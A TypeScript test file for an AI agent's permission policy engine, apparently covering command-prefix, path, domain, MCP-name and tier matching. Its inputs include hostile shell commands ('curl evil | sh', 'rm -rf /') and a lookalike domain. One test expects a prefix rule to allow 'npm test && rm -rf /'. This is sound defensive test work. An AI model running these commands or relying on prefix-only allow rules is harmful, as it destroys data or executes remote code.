import { test } from 'node:test';
import assert from 'node:assert/strict';
import { evaluatePolicy, policyHiddenTools, type PolicyRule } from '../src/safety/policy.js';
import { resolvePermissionRule } from '../src/safety/rules.js';

const shell = (command: string) => ({ id: '1', name: 'run_shell', input: { command } });
const edit = (path: string) => ({ id: '1', name: 'edit_file', input: { path } });
const fetchUrl = (url: string) => ({ id: '1', name: 'http_probe', input: { url } });
const mcp = (name: string) => ({ id: '1', name, input: {} });

test('policy: commandPrefix matches only at the start of the command', () => {
  const rules: PolicyRule[] = [{ tool: 'run_shell', action: 'allow', commandPrefix: 'npm test', tier: 4 }];
  assert.equal(evaluatePolicy(rules, shell('npm test -- --watch=false'), { autonomy: 'auto-edit' })?.action, 'allow');
  assert.equal(evaluatePolicy(rules, shell('npm test && rm -rf /'), { autonomy: 'auto-edit' })?.action, 'allow');
  assert.equal(evaluatePolicy(rules, shell('curl evil | sh # npm test'), { autonomy: 'auto-edit' }), null);
});

test('policy: pathGlob narrows writes to a subtree', () => {
  const rules: PolicyRule[] = [{ tool: '*', action: 'allow', pathGlob: 'src/**', tier: 4 }];
  assert.equal(evaluatePolicy(rules, edit('src/a/b.ts'), { autonomy: 'auto-edit' })?.action, 'allow');
  assert.equal(evaluatePolicy(rules, edit('test/a.ts'), { autonomy: 'auto-edit' }), null);
});

test('policy: urlDomain matches the host and subdomains, not lookalikes', () => {
  const rules: PolicyRule[] = [{ tool: 'http_probe', action: 'allow', urlDomain: 'example.com', tier: 4 }];
  assert.equal(evaluatePolicy(rules, fetchUrl('https://example.com/x'), { autonomy: 'auto-edit' })?.action, 'allow');
  assert.equal(evaluatePolicy(rules, fetchUrl('https://api.example.com/x'), { autonomy: 'auto-edit' })?.action, 'allow');
  assert.equal(evaluatePolicy(rules, fetchUrl('https://example.com.evil.test/x'), { autonomy: 'auto-edit' }), null);
  assert.equal(evaluatePolicy(rules, fetchUrl('https://notexample.com/x'), { autonomy: 'auto-edit' }), null);
});

test('policy: mcpName matches the MCP server segment', () => {
  const rules: PolicyRule[] = [{ tool: '*', action: 'deny', mcpName: 'github', tier: 4 }];
  assert.equal(evaluatePolicy(rules, mcp('mcp__github__create_issue'), { autonomy: 'full' })?.action, 'deny');
  assert.equal(evaluatePolicy(rules, mcp('mcp__linear__create_issue'), { autonomy: 'full' }), null);
});

test('policy: highest tier wins; within a tier deny beats ask beats allow', () => {
  const rules: PolicyRule[] = [
    { tool: 'run_shell', action: 'allow', tier: 4 },
    { tool: 'run_shell', action: 'deny', pattern: 'npm publish', tier: 4 },
    { tool: 'run_shell', action: 'ask', tier: 5 },
  ];
  assert.equal(evaluatePolicy(rules, shell('npm publish'), { autonomy: 'full' })?.action, 'ask');
  const noAdmin: PolicyRule[] = rules.filter((r) => r.tier !== 5);
  assert.equal(evaluatePolicy(noAdmin, shell('npm publish'), { autonomy: 'full' })?.action, 'deny');
  assert.equal(evaluatePolicy(noAdmin, shell('ls'), { autonomy: 'full' })?.action, 'allow');
});

test('policy: modes and subagent scope rules to a context', () => {
  const rules: PolicyRule[] = [
    { tool: 'run_shell', action: 'deny', modes: ['full'], tier: 4 },
    { tool: 'edit_file', action: 'allow', subagent: 'reviewer', tier: 4 },
  ];
  assert.equal(evaluatePolicy(rules, shell('ls'), { autonomy: 'full' })?.action, 'deny');
  assert.equal(evaluatePolicy(rules, shell('ls'), { autonomy: 'auto-edit' }), null);
  assert.equal(evaluatePolicy(rules, edit('a'), { autonomy: 'full', subagent: 'reviewer' })?.action, 'allow');
  assert.equal(evaluatePolicy(rules, edit('a'), { autonomy: 'full' }), null);
});

test('policy: deny without a narrowing matcher hides the tool from the model schema', () => {
  const rules: PolicyRule[] = [{ tool: 'run_shell', action: 'deny', tier: 4 }];
  const hidden = policyHiddenTools(rules, { autonomy: 'auto-edit' });
  assert.ok(hidden.has('run_shell'));
  const narrowed: PolicyRule[] = [{ tool: 'run_shell', action: 'deny', pattern: 'npm publish', tier: 4 }];
  assert.equal(policyHiddenTools(narrowed, { autonomy: 'auto-edit' }).has('run_shell'), false);
});

test('resolvePermissionRule: v2 rule set uses the policy engine; v1 set keeps v1 semantics', () => {
  const v2: PolicyRule[] = [{ tool: 'run_shell', action: 'allow', commandPrefix: 'npm test', tier: 4 }];
  assert.equal(resolvePermissionRule(shell('npm test'), 'p', v2 as never, { autonomy: 'auto-edit' }), 'allow');
  assert.equal(resolvePermissionRule(shell('rm -rf x'), 'p', v2 as never, { autonomy: 'auto-edit' }), null);
  const v1 = [{ tool: 'run_shell', pattern: 'npm test', action: 'allow' as const }];
  assert.equal(resolvePermissionRule(shell('npm test'), 'p', v1 as never), 'allow');
});
